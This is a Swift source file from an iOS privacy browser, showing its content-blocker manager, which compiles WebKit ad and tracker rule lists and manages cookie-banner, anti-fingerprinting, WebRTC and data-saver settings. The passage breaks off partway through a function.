import AVFoundation
import Foundation
import os
import SwiftUI
import WebKit

enum UBOLFilteringMode: String, CaseIterable, Identifiable {
    case basic
    case optimal
    case complete

    var id: String { rawValue }

    var title: String {
        switch self {
        case .basic: return "Basic"
        case .optimal: return "Optimal"
        case .complete: return "Complete"
        }
    }

    var description: String {
        switch self {
        case .basic: return "Network blocking only: ad servers, ad URL paths and trackers (EasyList, EasyPrivacy, AdGuard, uBlock filters, Peter Lowe)."
        case .optimal: return "Network + element hiding (collapses leftover ad slots and sponsored cards) + site scriptlets (e.g. video-player ads) + tracking-parameter & 3rd-party beacon protection."
        case .complete: return "Optimal + strict 3rd-party beacon & telemetry blocking."
        }
    }
}

/// Settings > Privacy > Cookie Banner Handling (`ag_cookieBannerMode`).
enum CookieBannerMode: String, CaseIterable, Identifiable {
    /// Consent-O-Matic (bundled `consent-o-matic.js`): walks into each CMP's settings and switches off every
    /// category, including "legitimate interest" toggles. Opt-in: its ~515 KB bundle is parsed on every page load.
    case consentOMatic
    /// DuckDuckGo Autoconsent (bundled `autoconsent.js`): opts out through each CMP's reject path. The default
    /// (lighter per page load than Consent-O-Matic).
    case autoconsent
    case off

    var id: String { rawValue }

    var title: String {
        switch self {
        case .consentOMatic: return "Consent-O-Matic"
        case .autoconsent: return "DuckDuckGo Autoconsent"
        case .off: return "Off"
        }
    }

    var description: String {
        switch self {
        case .consentOMatic:
            return "Opens each cookie banner's settings and turns off every non-essential category, including \"legitimate interest\"."
        case .autoconsent:
            return "Uses each cookie banner's Reject path to decline non-essential cookies."
        case .off:
            return "Cookie banners are left for you to answer."
        }
    }

    /// Only used when the user never picked a mode (an explicit choice is stored under `ag_cookieBannerMode`).
    static let defaultMode: CookieBannerMode = .autoconsent
}

/// The Ad & Tracker Blocker's compiled filter lists, built by `scripts/build_filter_lists.py`.
/// Listed in compile order: WebKit's rule-list store compiles one list at a time, so the lists that matter most for
/// the first page go first.
enum FilterRuleList: String, CaseIterable, Sendable {
    /// Ad servers + ad URL paths (resource types, $domain if-/unless-domain, @@ exceptions).
    case ads
    /// Third-party trackers & analytics.
    case trackers
    /// Generic + site-specific element hiding (Optimal / Complete modes).
    case cosmetic
    /// App-install banners, pop-up / promo overlays (Settings > Privacy > Block Annoyances).
    case annoyances

    var resourceName: String { "rules_\(rawValue)" }

    static let identifierPrefix = "com.alzaden.prisim.rules."

    /// Versioned store identifier: the content hash from `rules_manifest.json`, so a list is compiled once per
    /// content change and every later launch is a cache lookup.
    var identifier: String {
        Self.identifierPrefix + rawValue + "." + (Self.manifestHashes[rawValue] ?? Self.bundleVersion)
    }

    /// `rules_manifest.json`, parsed once (lazily, thread-safe): per-list hash and rule count, plus the build date.
    private struct Manifest {
        var hashes: [String: String] = [:]
        var ruleCounts: [String: Int] = [:]
        var generated: Date?
        var fingerprint: String = ""
    }

    private static let manifest: Manifest = {
        guard let url = Bundle.main.url(forResource: "rules_manifest", withExtension: "json"),
              let data = try? Data(contentsOf: url),
              let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else { return Manifest() }
        var result = Manifest()
        var parts: [String] = []
        if let lists = json["lists"] as? [String: [String: Any]] {
            result.hashes = lists.compactMapValues { $0["sha"] as? String }
            result.ruleCounts = lists.compactMapValues { ($0["rules"] as? NSNumber)?.intValue }
            parts = lists.compactMap { name, info in (info["sha"] as? String).map { "\(name)=\($0)" } }
        }
        if let scriptlets = (json["scriptlets"] as? [String: Any])?["sha"] as? String {
            parts.append("scriptlets=\(scriptlets)")
        }
        result.fingerprint = parts.sorted().joined(separator: ";")
        if let generated = json["generated"] as? String {
            let formatter = DateFormatter()
            // Local midnight of the build day, so it displays as that same calendar day in every time zone.
            formatter.locale = Locale(identifier: "en_US_POSIX")
            formatter.dateFormat = "yyyy-MM-dd"
            result.generated = formatter.date(from: generated)
        }
        return result
    }()

    private static var manifestHashes: [String: String] { manifest.hashes }

    /// WebKit rules this list compiles to (from `rules_manifest.json`; 0 when unknown).
    var ruleCount: Int { Self.manifest.ruleCounts[rawValue] ?? 0 }

    /// When `scripts/build_filter_lists.py` built the bundled lists (`generated` in `rules_manifest.json`).
    static var bundledListsDate: Date? { manifest.generated }

    /// Every content hash in `rules_manifest.json` (all lists + the scriptlet table), in a stable order. Changes
    /// exactly when an app update ships different filters.
    static var manifestFingerprint: String { manifest.fingerprint }

    private static let bundleVersion: String = {
        let info = Bundle.main.infoDictionary
        return "\(info?["CFBundleShortVersionString"] as? String ?? "0")-\(info?["CFBundleVersion"] as? String ?? "0")"
    }()
}

/// Tiny single-rule lists with their own switches (Settings > Privacy), attached next to the bundled filter lists and
/// detached with them by the per-site Ad & Tracker Blocker switch. Compiled once, then a store lookup on every launch.
enum SupplementalRuleList: String, CaseIterable, Sendable {
    /// Web fonts served from another site (font CDNs see every page that uses them).
    case thirdPartyFonts
    /// `<a ping>` hyperlink auditing and `navigator.sendBeacon` requests.
    case pingBeacons

    var identifier: String {
        switch self {
        case .thirdPartyFonts: return "com.alzaden.prisim.fonts"
        case .pingBeacons: return "com.alzaden.prisim.ping"
        }
    }

    var json: String {
        switch self {
        case .thirdPartyFonts:
            return #"[{"trigger":{"url-filter":".*","resource-type":["font"],"load-type":["third-party"]},"action":{"type":"block"}}]"#
        case .pingBeacons:
            return #"[{"trigger":{"url-filter":".*","resource-type":["ping"]},"action":{"type":"block"}}]"#
        }
    }
}

/// Compiles and applies the Ad & Tracker Blocker filter lists and filtering modes.
@MainActor
final class ContentBlockerManager: ObservableObject {
    @Published var ubolEnabled: Bool {
        didSet {
            UserDefaults.standard.set(ubolEnabled, forKey: Self.ubolEnabledKey)
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    @Published var ubolMode: UBOLFilteringMode {
        didSet {
            UserDefaults.standard.set(ubolMode.rawValue, forKey: Self.ubolModeKey)
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    /// Block Annoyances (Settings > Privacy): app-install banners, pop-up and promo overlays. On by default.
    @Published var blockAnnoyances: Bool {
        didSet {
            guard blockAnnoyances != oldValue else { return }
            UserDefaults.standard.set(blockAnnoyances, forKey: Self.blockAnnoyancesKey)
            configuredControllers.removeAll()
            scriptletEngine.clearCache()
            onSettingsChanged?()
        }
    }

    @Published var antiFingerprintingEnabled: Bool {
        didSet {
            UserDefaults.standard.set(antiFingerprintingEnabled, forKey: Self.antiFingerprintingKey)
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    /// Reports a common iPhone screen size instead of the real hardware dimensions. On by default.
    @Published var maskScreenSize: Bool {
        didSet {
            UserDefaults.standard.set(maskScreenSize, forKey: Self.maskScreenKey)
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    /// Spoofs the timezone to UTC. Off by default: it shifts every time a site displays.
    @Published var maskTimezone: Bool {
        didSet {
            UserDefaults.standard.set(maskTimezone, forKey: Self.maskTimezoneKey)
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    /// Stubs out the WebRTC peer-connection APIs so sites can't discover local/public IPs via STUN/ICE.
    /// On by default; turn off to allow in-browser video calls.
    @Published var blockWebRTC: Bool {
        didSet {
            guard blockWebRTC != oldValue else { return }
            UserDefaults.standard.set(blockWebRTC, forKey: Self.blockWebRTCKey)
            configuredControllers.removeAll()
            reloadAfterNextApply = true
            onSettingsChanged?()
        }
    }

    /// Disables Picture-in-Picture and AirPlay so media can't be handed off to an external AVPlayer. Off by default.
    @Published var strictMediaPrivacy: Bool {
        didSet {
            guard strictMediaPrivacy != oldValue else { return }
            UserDefaults.standard.set(strictMediaPrivacy, forKey: Self.strictMediaPrivacyKey)
            configuredControllers.removeAll()
            reloadAfterNextApply = true
            onSettingsChanged?()
        }
    }

    /// Which engine answers cookie-consent banners (rejecting all non-essential cookies). DuckDuckGo Autoconsent by default.
    @Published var cookieBannerMode: CookieBannerMode {
        didSet {
            guard cookieBannerMode != oldValue else { return }
            UserDefaults.standard.set(cookieBannerMode.rawValue, forKey: Self.cookieBannerModeKey)
            // The other engine's wrapped ~500 KB source is dead weight now.
            dropConsentCaches()
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    /// Blocks pop-ups and redirects that weren't triggered by a recent tap, and keeps installed apps from
    /// hijacking web links (external app URLs need confirmation). On by default. Read live by `BrowserTab`.
    @Published var blockPopups: Bool {
        didSet {
            guard blockPopups != oldValue else { return }
            UserDefaults.standard.set(blockPopups, forKey: Self.blockPopupsKey)
            // Re-applies the window-opening preference to open tabs (see `prepareAndApply`).
            onSettingsChanged?()
        }
    }

    /// Media keeps playing (as audio) when the tab is switched, the app leaves the screen or the phone locks.
    /// Pages are told they're still visible while something plays (see `BackgroundPlayback`). On by default.
    @Published var backgroundPlayback: Bool {
        didSet {
            guard backgroundPlayback != oldValue else { return }
            UserDefaults.standard.set(backgroundPlayback, forKey: Self.backgroundPlaybackKey)
            configuredControllers.removeAll()
            if !backgroundPlayback { BackgroundKeepAlive.shared.stop() }
            onSettingsChanged?()
        }
    }

    /// Blocks web fonts loaded from other sites (pages fall back to system fonts; icon fonts may show as boxes).
    /// Off by default. Rule list: `com.alzaden.prisim.fonts`.
    @Published var blockThirdPartyFonts: Bool {
        didSet {
            guard blockThirdPartyFonts != oldValue else { return }
            UserDefaults.standard.set(blockThirdPartyFonts, forKey: Self.blockThirdPartyFontsKey)
            supplementalSettingDidChange()
        }
    }

    /// Blocks `<a ping>` hyperlink-auditing requests and `navigator.sendBeacon` calls. On by default.
    /// Rule list: `com.alzaden.prisim.ping`.
    @Published var blockPingBeacons: Bool {
        didSet {
            guard blockPingBeacons != oldValue else { return }
            UserDefaults.standard.set(blockPingBeacons, forKey: Self.blockPingBeaconsKey)
            supplementalSettingDidChange()
        }
    }

    /// Data Saver (Settings → Customization → Browsing & Performance): blocks images, web fonts and media with one
    /// rule list (`com.alzaden.prisim.datasaver`). Independent of the Ad & Tracker Blocker and its per-site switch.
    /// Off by default.
    @Published var dataSaverEnabled: Bool {
        didSet {
            guard dataSaverEnabled != oldValue else { return }
            UserDefaults.standard.set(dataSaverEnabled, forKey: Self.dataSaverEnabledKey)
            if dataSaverEnabled { startLoadingDataSaverList() }
            configuredControllers.removeAll()
            onSettingsChanged?()
        }
    }

    var onSettingsChanged: (() -> Void)?

    nonisolated static let dataSaverEnabledKey = "ag_dataSaverEnabled"
    /// Data Saver → Disable JavaScript (read by `BrowserTab.decidePolicyFor`; per-site settings override it).
    nonisolated static let dataSaverDisableJSKey = "ag_dataSaverDisableJS"
    static let dataSaverIdentifier = "com.alzaden.prisim.datasaver"
    /// Images, fonts and media; documents, scripts and stylesheets still load.
    static let dataSaverRuleJSON = #"[{"trigger":{"url-filter":".*","resource-type":["image","font","media"]},"action":{"type":"block"}}]"#

    nonisolated static var isDataSaverEnabled: Bool {
        UserDefaults.standard.bool(forKey: dataSaverEnabledKey)
    }

    nonisolated static var isDataSaverJSDisabled: Bool {
        UserDefaults.standard.bool(forKey: dataSaverDisableJSKey)
    }

    static let blockThirdPartyFontsKey = "ag_blockThirdPartyFonts"
    static let blockPingBeaconsKey = "ag_blockPingBeacons"
    nonisolated static let backgroundPlaybackKey = "ag_backgroundPlayback"
    /// Legacy on/off switch (DuckDuckGo autoconsent); only read to migrate "off" to `CookieBannerMode.off`.
    static let autoconsentEnabledKey = "ag_autoconsentEnabled"
    static let cookieBannerModeKey = "ag_cookieBannerMode"
    nonisolated static let blockPopupsKey = "ag_blockPopups"
    nonisolated static let blockWebRTCKey = "ag_blockWebRTC"
    nonisolated static let strictMediaPrivacyKey = "ag_strictMediaPrivacy"
    static let blockAnnoyancesKey = "ag_blockAnnoyances"
    private static let ubolEnabledKey = "ag_ubolEnabled"
    private static let ubolModeKey = "ag_ubolMode"
    private static let antiFingerprintingKey = "ag_antiFingerprintingEnabled"
    /// Kept under its pre-split name so existing users keep their timezone choice.
    private static let maskTimezoneKey = "ag_maskTimezoneAndScreen"
    private static let maskScreenKey = "ag_maskScreenSize"
    /// Every store identifier Prisim ever created starts with this; stale ones are removed after a list update.
    private static let storeIdentifierPrefix = "com.alzaden.prisim."
    private static let logger = Logger(subsystem: "com.alzaden.prisim", category: "ContentBlocker")

    /// Compiled (or cache-loaded) filter lists, attached to content controllers as each one becomes available.
    private var compiledLists: [FilterRuleList: WKContentRuleList] = [:]
    /// In-flight loads (store lookup, then on a miss: off-main-thread read + compile), one per list.
    private var listTasks: [FilterRuleList: Task<WKContentRuleList?, Never>] = [:]
    /// Lists that failed to load or compile (logged); never retried in this session.
    private var failedLists = Set<FilterRuleList>()
    /// Compiled (or cache-loaded) single-rule lists (fonts / ping), and their in-flight loads.
    private var supplementalLists: [SupplementalRuleList: WKContentRuleList] = [:]
    private var supplementalTasks: [SupplementalRuleList: Task<Void, Never>] = [:]
    /// The compiled (or cache-loaded) Data Saver list, and its in-flight load.
    private var dataSaverList: WKContentRuleList?
    private var dataSaverTask: Task<Void, Never>?
    /// The last load task created, so compiles queue up in `FilterRuleList` order.
    private var lastListTask: Task<WKContentRuleList?, Never>?
    private var didRemoveStaleLists = false
    private let createdAt = Date()
    /// Content controllers configured by this manager (weak), so lists that finish compiling attach right away.
    private let liveControllers = NSHashTable<WKUserContentController>.weakObjects()
    /// Tabs that started a main-frame load while a required list was still compiling (first launch / newly
    /// enabled list). They reload once when every required list is attached, so no page stays unfiltered.
    private let unfilteredTabs = NSHashTable<BrowserTab>.weakObjects()
    private var configuredControllers = Set<ObjectIdentifier>()
    /// Controllers whose rule lists are detached by the per-site switch (see `setRuleListsEnabled`).
    private var rulesDisabledControllers = Set<ObjectIdentifier>()
    /// Controllers that belong to Private tabs, so their Website Dark Mode script uses the in-memory Private overrides.
    private var privateControllers = Set<ObjectIdentifier>()
    /// The scriptlet user script currently attached to each controller (only for sites that have scriptlets).
    private var scriptletScripts: [ObjectIdentifier: (source: String, script: WKUserScript)] = [:]
    let scriptletEngine = ScriptletEngine()
    /// Settings > Privacy > Custom Blocklists (`com.alzaden.prisim.custom`), attached after the bundled lists.
    let customBlocklists = CustomBlocklistManager()
    /// Set when a toggle changes that only takes effect at document start; open pages are reloaded once
    /// the new scripts have been attached.
    private var reloadAfterNextApply = false
    private var memoryWarningObserver: NSObjectProtocol?

    private lazy var webRTCUserScript: WKUserScript = {
        WKUserScript(source: Self.blockWebRTCScript, injectionTime: .atDocumentStart, forMainFrameOnly: false)
    }()

    private lazy var mediaPrivacyUserScript: WKUserScript = {
        WKUserScript(source: Self.strictMediaPrivacyScript, injectionTime: .atDocumentStart, forMainFrameOnly: false)
    }()

    private lazy var privacyUserScript: WKUserScript = {
        WKUserScript(
            source: Self.ubolPrivacyScript,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: false
        )
    }()

    /// Wrapped consent engine source for the selected mode and per-site exceptions. The ~480–520 KB bundle is
    /// read and wrapped off the main actor (the old synchronous read blocked the UI on the first banner), then
    /// cached until the mode or the skip list changes. Autoconsent runs in the `.page` world; Consent-O-Matic in
    /// `ConsentOMatic.world`. Only the wrapped source is kept (no main-frame `WKUserScript` is built); it is
    /// evaluated on demand by the lazy loader when a page shows a consent banner. Dropped on a memory warning and
    /// when the mode changes.
    private var consentEngineCache: (mode: CookieBannerMode, skip: Set<String>, source: String)?
    /// In-flight off-main bundle read / wrap, coalesced per mode + skip list.
    private var consentEngineTask: Task<String?, Never>?
    private var consentEngineTaskKey: (mode: CookieBannerMode, skip: Set<String>)?
    /// Bumped by `dropConsentCaches()`, so a load started before a mode change never fills the new cache.
    private var consentEngineGeneration = 0

    /// Starts loading / wrapping the selected engine off the main thread ahead of the first consent banner.
    private func preloadConsentEngine() {
        guard hasConsentEngine else { return }
        Task { [weak self] in _ = await self?.activeConsentEngine() }
    }

    /// The wrapped consent engine source for `mode` and `skip`, read and wrapped off the main actor and cached.
    private func consentEngineSource(mode: CookieBannerMode, skip: Set<String>) async -> String? {
        guard mode != .off else { return nil }
        if let cache = consentEngineCache, cache.mode == mode, cache.skip == skip { return cache.source }
        if let task = consentEngineTask, let key = consentEngineTaskKey, key.mode == mode, key.skip == skip {
            return await task.value
        }
        let generation = consentEngineGeneration
        let task = Task.detached(priority: .userInitiated) { () -> String? in
            let bundle: String?
            switch mode {
            case .autoconsent: bundle = Self.loadAutoconsentBundle()
            case .consentOMatic: bundle = Self.loadConsentOMaticBundle()
            case .off: bundle = nil
            }
            guard let bundle else { return nil }
            return Self.consentScriptSource(bundle: bundle, skip: skip)
        }
        consentEngineTask = task
        consentEngineTaskKey = (mode, skip)
        let source = await task.value
        if generation == consentEngineGeneration {
            if let key = consentEngineTaskKey, key.mode == mode, key.skip == skip {
                consentEngineTask = nil
                consentEngineTaskKey = nil
            }
            // Don't cache a stale skip set when per-site exceptions changed while the bundle loaded.
            if let source, mode == cookieBannerMode, skip == SiteContentBlocking.shared.disabledSites {
                consentEngineCache = (mode, skip, source)
            }
        }
        return source
    }

    private lazy var autoconsentFrameStubScript: WKUserScript = {
        WKUserScript(
            source: AutoconsentFrames.stubScript,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: false,
            in: AutoconsentFrames.world
        )
    }()

    /// Holds this manager weakly, so content controllers (which retain their handlers) never keep it alive.
    private lazy var autoconsentFrameHandler = AutoconsentFrames.Handler(manager: self)
    private lazy var consentProbeHandler = ConsentProbe.Handler(manager: self)

    /// The wrapped consent engine (and its content world) for the selected cookie-banner mode, if any. The bundle
    /// read and wrapping run off the main actor; call only when the engine is about to be evaluated.
    private func activeConsentEngine() async -> (source: String, world: WKContentWorld)? {
        let mode = cookieBannerMode
        guard mode != .off else { return nil }
        let skip = SiteContentBlocking.shared.disabledSites
        guard let source = await consentEngineSource(mode: mode, skip: skip) else { return nil }
        // The mode or per-site exceptions may have changed while the bundle loaded: use the current ones.
        if mode != cookieBannerMode || skip != SiteContentBlocking.shared.disabledSites {
            return await activeConsentEngine()
        }
        switch mode {
        case .autoconsent:
            return (source, WKContentWorld.page)
        case .consentOMatic:
            return (source, ConsentOMatic.world)
        case .off:
            return nil
        }
    }

    /// True when a cookie-banner engine is selected and bundled. Cheap (no bundle read, no wrapping): used on every
    /// apply pass and probe message, where the old check built the wrapped ~500 KB source just to test it for nil.
    private var hasConsentEngine: Bool {
        switch cookieBannerMode {
        case .autoconsent: return Self.hasAutoconsentResource
        case .consentOMatic: return Self.hasConsentOMaticResource
        case .off: return false
        }
    }

    nonisolated private static let hasAutoconsentResource =
        Bundle.main.url(forResource: "autoconsent", withExtension: "js") != nil
    nonisolated private static let hasConsentOMaticResource =
        Bundle.main.url(forResource: "consent-o-matic", withExtension: "js") != nil

    /// Wrapped consent sources are rebuilt on demand; dropped on a memory warning and when the mode changes.
    private func dropConsentCaches() {
        consentEngineGeneration += 1
        consentEngineTask?.cancel()
        consentEngineTask = nil
        consentEngineTaskKey = nil
        consentEngineCache = nil
    }

    /// Anti-Anti-Adblock (per site, Page Tools): content controllers whose current site has it switched on.
    private var antiAdblockControllers = Set<ObjectIdentifier>()

    private lazy var antiAdblockUserScript: WKUserScript = {
        WKUserScript(source: AntiAdblockWall.script, injectionTime: .atDocumentStart, forMainFrameOnly: false, in: .page)
    }()

    /// Disable Input Auto-Zoom (Settings > Customization): keeps WebKit from zooming in on focused small-text fields.
    private lazy var inputAutoZoomUserScript: WKUserScript = {
        WKUserScript(source: InputAutoZoom.script, injectionTime: .atDocumentStart, forMainFrameOnly: true, in: .page)
    }()

    /// Userscripts last attached, reused when scripts must be re-attached outside an apply pass.
    private var lastUserscripts: [WKUserScript] = []

    /// Cached anti-fingerprinting script (rebuilt only when its options change).
    private var fingerprintScriptCache: (maskScreen: Bool, maskTimezone: Bool, script: WKUserScript)?

    private func fingerprintUserScript() -> WKUserScript {
        if let cache = fingerprintScriptCache,
           cache.maskScreen == maskScreenSize, cache.maskTimezone == maskTimezone {
            return cache.script
        }
        let script = WKUserScript(
            source: Self.antiFingerprintingScript(maskScreen: maskScreenSize, maskTimezone: maskTimezone),
            injectionTime: .atDocumentStart,
            forMainFrameOnly: false
        )
        fingerprintScriptCache = (maskScreenSize, maskTimezone, script)
        return script
    }

    /// Keeps media playing while the page is hidden (Z-Browser's `BackgroundPlayback`).
    private lazy var backgroundPlaybackUserScript: WKUserScript = {
        WKUserScript(source: BackgroundPlayback.script, injectionTime: .atDocumentStart, forMainFrameOnly: false, in: .page)
    }()

    /// "Request Desktop Website" viewport rewrite (Z-Browser's `DesktopViewportScript`). Installed on iPhone only;
    /// the script itself only acts when the tab sends the desktop (Macintosh) user agent, so a content controller
    /// shared with a pop-up tab never forces desktop layout on a tab in mobile mode.
    private lazy var desktopViewportUserScript: WKUserScript = {
        WKUserScript(source: DesktopViewportScript.source, injectionTime: .atDocumentStart, forMainFrameOnly: true, in: .page)
    }()

    /// Ensures `viewport-fit=cover` on iPhone Duo so full-bleed pages extend behind the unfolded status column.
    private lazy var duoViewportCoverUserScript: WKUserScript = {
        let source = """
        (function () {
          function apply() {
            var meta = document.querySelector('meta[name="viewport" i]');
            if (meta) {
              var c = meta.getAttribute('content') || '';
              if (/viewport-fit\\s*=/i.test(c)) {
                var next = c.replace(/viewport-fit\\s*=\\s*[^,\\s]+/i, 'viewport-fit=cover');
                if (next !== c) meta.setAttribute('content', next);
              } else {
                meta.setAttribute('content', c ? c + ', viewport-fit=cover' : 'viewport-fit=cover');
              }
              return true;
            }
            if (document.head) {
              var created = document.createElement('meta');
              created.name = 'viewport';
              created.content = 'width=device-width, initial-scale=1, viewport-fit=cover';
              document.head.appendChild(created);
              return true;
            }
            return false;
          }
          if (document.head) apply();
          var observer = null;
          if (typeof MutationObserver === 'function' && document.documentElement) {
            observer = new MutationObserver(function () {
              if (document.querySelector('meta[name="viewport" i]')) apply();
            });
            observer.observe(document.documentElement, { childList: true, subtree: true });
          }
          document.addEventListener('DOMContentLoaded', function () {
            apply();
            if (observer) { observer.disconnect(); observer = null; }
          }, { once: true });
        })();
        """
        return WKUserScript(source: source, injectionTime: .atDocumentStart, forMainFrameOnly: true, in: .page)
    }()

    init() {
        let defaults = UserDefaults.standard
        if defaults.object(forKey: Self.ubolEnabledKey) == nil {
            defaults.set(true, forKey: Self.ubolEnabledKey)
        }
        if defaults.object(forKey: Self.antiFingerprintingKey) == nil {
            defaults.set(true, forKey: Self.antiFingerprintingKey)
        }
        if defaults.object(forKey: Self.maskScreenKey) == nil {
            defaults.set(false, forKey: Self.maskScreenKey)
        }
        self.ubolEnabled = defaults.bool(forKey: Self.ubolEnabledKey)
        // Off by default (lean bundle); Settings > Privacy > Block Annoyances or a Recommended Stronger List turns it on.
        self.blockAnnoyances = defaults.object(forKey: Self.blockAnnoyancesKey) as? Bool ?? false
        self.antiFingerprintingEnabled = defaults.bool(forKey: Self.antiFingerprintingKey)
        self.maskScreenSize = defaults.bool(forKey: Self.maskScreenKey)
        self.maskTimezone = defaults.bool(forKey: Self.maskTimezoneKey)
        self.blockWebRTC = Self.isWebRTCBlocked
        self.strictMediaPrivacy = Self.isStrictMediaPrivacyEnabled
        if let raw = defaults.string(forKey: Self.cookieBannerModeKey), let mode = CookieBannerMode(rawValue: raw) {
            self.cookieBannerMode = mode
        } else if defaults.object(forKey: Self.autoconsentEnabledKey) as? Bool == false {
            // Someone who switched the old "Auto-Reject Cookie Banners" off keeps it off.
            self.cookieBannerMode = .off
        } else {
            self.cookieBannerMode = CookieBannerMode.defaultMode
        }
        self.blockPopups = Self.isBlockPopupsEnabled
        self.backgroundPlayback = Self.isBackgroundPlaybackEnabled
        self.blockThirdPartyFonts = defaults.object(forKey: Self.blockThirdPartyFontsKey) as? Bool ?? false
        self.blockPingBeacons = defaults.object(forKey: Self.blockPingBeaconsKey) as? Bool ?? true
        self.dataSaverEnabled = defaults.bool(forKey: Self.dataSaverEnabledKey)
        if let raw = defaults.string(forKey: Self.ubolModeKey) {
            if let mode = UBOLFilteringMode(rawValue: raw) {
                self.ubolMode = mode
            } else if raw == "advanced" {
                self.ubolMode = .complete
                defaults.set(UBOLFilteringMode.complete.rawValue, forKey: Self.ubolModeKey)
            } else {
                self.ubolMode = .optimal
            }
        } else {
            self.ubolMode = .optimal
        }
        // The rules manifest is lazily-initialised and static; warm it on a background thread now so the launch
        // tab's first lookup doesn't parse it synchronously on the main thread. Consent bundles (~500 KB each) are
        // loaded on demand when a consent banner actually triggers.
        Task.detached(priority: .userInitiated) {
            _ = FilterRuleList.ads.identifier
        }
        // Start on the rule lists and scriptlet table right away: cached lists are a fast store lookup, and on a
        // first launch the compile gets a head start while the UI comes up.
        if ubolEnabled {
            startLoadingRuleLists()
            scriptletEngine.startLoading()
        }
        startLoadingSupplementalLists()
        if dataSaverEnabled { startLoadingDataSaverList() }
        customBlocklists.onRuleListChanged = { [weak self] old, new in
            self?.customRuleListDidChange(old: old, new: new)
        }
        // When the blocker is enabled, `ruleListDidLoad` runs `removeStaleRuleListsIfNeeded()` once the required lists
        // are ready so it doesn't contend with startup `lookUpContentRuleList` calls. When disabled, defer cleanup.
        if !ubolEnabled {
            Task { @MainActor [weak self] in
                try? await Task.sleep(nanoseconds: 3_000_000_000)
                self?.removeStaleRuleListsIfNeeded()
            }
        }
        flushDiskCacheIfFiltersChanged()
        // Memory warning: drop what's rebuilt on demand (wrapped consent sources, built scriptlet sources).
        memoryWarningObserver = NotificationCenter.default.addObserver(
            forName: UIApplication.didReceiveMemoryWarningNotification, object: nil, queue: .main
        ) { [weak self] _ in
            MainActor.assumeIsolated {
                self?.dropConsentCaches()
                self?.scriptletEngine.clearCache()
            }
        }
    }

    private static let filterFingerprintKey = "ag_rulesManifestFingerprint"

    /// After an app update that changed the bundled filters (any SHA in `rules_manifest.json`), WebKit's HTTP disk
    /// cache can still hold ad / tracker scripts fetched under the old rules, which a cached page load would then
    /// reuse. Clears `WKWebsiteDataTypeDiskCache` only, once per manifest change: cookies, local storage, IndexedDB
    /// and every other kind of site data are never touched. A missing fingerprint (first install, or an update from a
    /// build that didn't record one) also flushes: on a fresh install the cache is empty anyway.
    private func flushDiskCacheIfFiltersChanged() {
        Task.detached(priority: .utility) {
            let fingerprint = FilterRuleList.manifestFingerprint
            guard !fingerprint.isEmpty else { return }
            await MainActor.run {
                let defaults = UserDefaults.standard
                let previous = defaults.string(forKey: Self.filterFingerprintKey)
                guard previous != fingerprint else { return }
                defaults.set(fingerprint, forKey: Self.filterFingerprintKey)
                WKWebsiteDataStore.default().removeData(
                    ofTypes: [WKWebsiteDataTypeDiskCache], modifiedSince: .distantPast
                ) {
                    Self.logger.info("Filter lists changed: flushed WebKit disk cache")
                    DiagnosticsManager.shared.record("Filter lists changed: flushed WebKit disk cache", category: "ContentBlocker")
                }
            }
        }
    }

    func invalidateAll() {
        configuredControllers.removeAll()
    }

    /// "Disable Input Auto-Zoom" (`InputAutoZoom.storageKey`, an `@AppStorage` toggle) changed: re-attach scripts and
    /// reload open pages, since the viewport fix only runs at document start.
    func inputAutoZoomSettingDidChange() {
        configuredControllers.removeAll()
        reloadAfterNextApply = true
        onSettingsChanged?()
    }

    /// Persisted "Block WebRTC" value (defaults to true when never set).
    nonisolated static var isWebRTCBlocked: Bool {
        UserDefaults.standard.object(forKey: blockWebRTCKey) as? Bool ?? true
    }

    /// Persisted "Block Popups & App Redirects" value (defaults to true when never set).
    nonisolated static var isBlockPopupsEnabled: Bool {
        UserDefaults.standard.object(forKey: blockPopupsKey) as? Bool ?? true
    }

    /// Persisted "Background Audio Playback" value (defaults to true when never set).
    nonisolated static var isBackgroundPlaybackEnabled: Bool {
        UserDefaults.standard.object(forKey: backgroundPlaybackKey) as? Bool ?? true
    }

    /// Persisted "Restrict Media Players" value (defaults to false when never set).
    nonisolated static var isStrictMediaPrivacyEnabled: Bool {
        UserDefaults.standard.bool(forKey: strictMediaPrivacyKey)
    }

    /// Applies the current media-player policy to a configuration before its web view is created.
    /// WebKit copies these flags at creation, so open tabs additionally get `strictMediaPrivacyScript`.
    static func applyMediaPolicy(to config: WKWebViewConfiguration) {
        let strict = isStrictMediaPrivacyEnabled
        config.allowsInlineMediaPlayback = true
        config.allowsPictureInPictureMediaPlayback = !strict
        config.allowsAirPlayForMediaPlayback = !strict
    }

    func prepareAndApply(to tabs: [BrowserTab], userscripts: [WKUserScript] = []) async {
        // The host list behind the per-tab "trackers blocked" count loads lazily on the first report
        // (`BrowserTab.recordUnloadedResources`), so launch doesn't pay for it.
        if ubolEnabled {
            startLoadingRuleLists()
            scriptletEngine.startLoading()
            await scriptletEngine.waitUntilLoaded()
            // Cached lists come back from the store in milliseconds. On a first launch this waits for the compile;
            // callers that can't wait (the launch tab) start loading after a short cap and are covered by
            // `unfilteredTabs` (lists attach as they finish, then those tabs reload once).
            for list in requiredLists {
                _ = await listTasks[list]?.value
            }
        }
        // The custom list is a store lookup at launch (compiled once when the user edits it).
        await customBlocklists.loadTask?.value
        // The fonts / ping lists are one rule each: a store lookup, or a compile of a few milliseconds.
        startLoadingSupplementalLists()
        for list in enabledSupplementalLists {
            await supplementalTasks[list]?.value
        }
        if dataSaverEnabled {
            startLoadingDataSaverList()
            await dataSaverTask?.value
        }

        // Drop identifiers of controllers that belonged to closed tabs. ObjectIdentifiers can be reused
        // after deallocation, so a stale entry could make a brand-new tab look "already configured".
        // `webViewConfiguration` shares the content controller with the tab's web view without creating one.
        let prepared = tabs.filter(\.hasWebConfiguration)
        let liveKeys = Set(prepared.map { ObjectIdentifier($0.webViewConfiguration.userContentController) })
        configuredControllers.formIntersection(liveKeys)
        rulesDisabledControllers.formIntersection(liveKeys)
        privateControllers.formIntersection(liveKeys)
        antiAdblockControllers.formIntersection(liveKeys)
        scriptletScripts = scriptletScripts.filter { liveKeys.contains($0.key) }

        for tab in prepared {
            configure(tab, userscripts: userscripts)
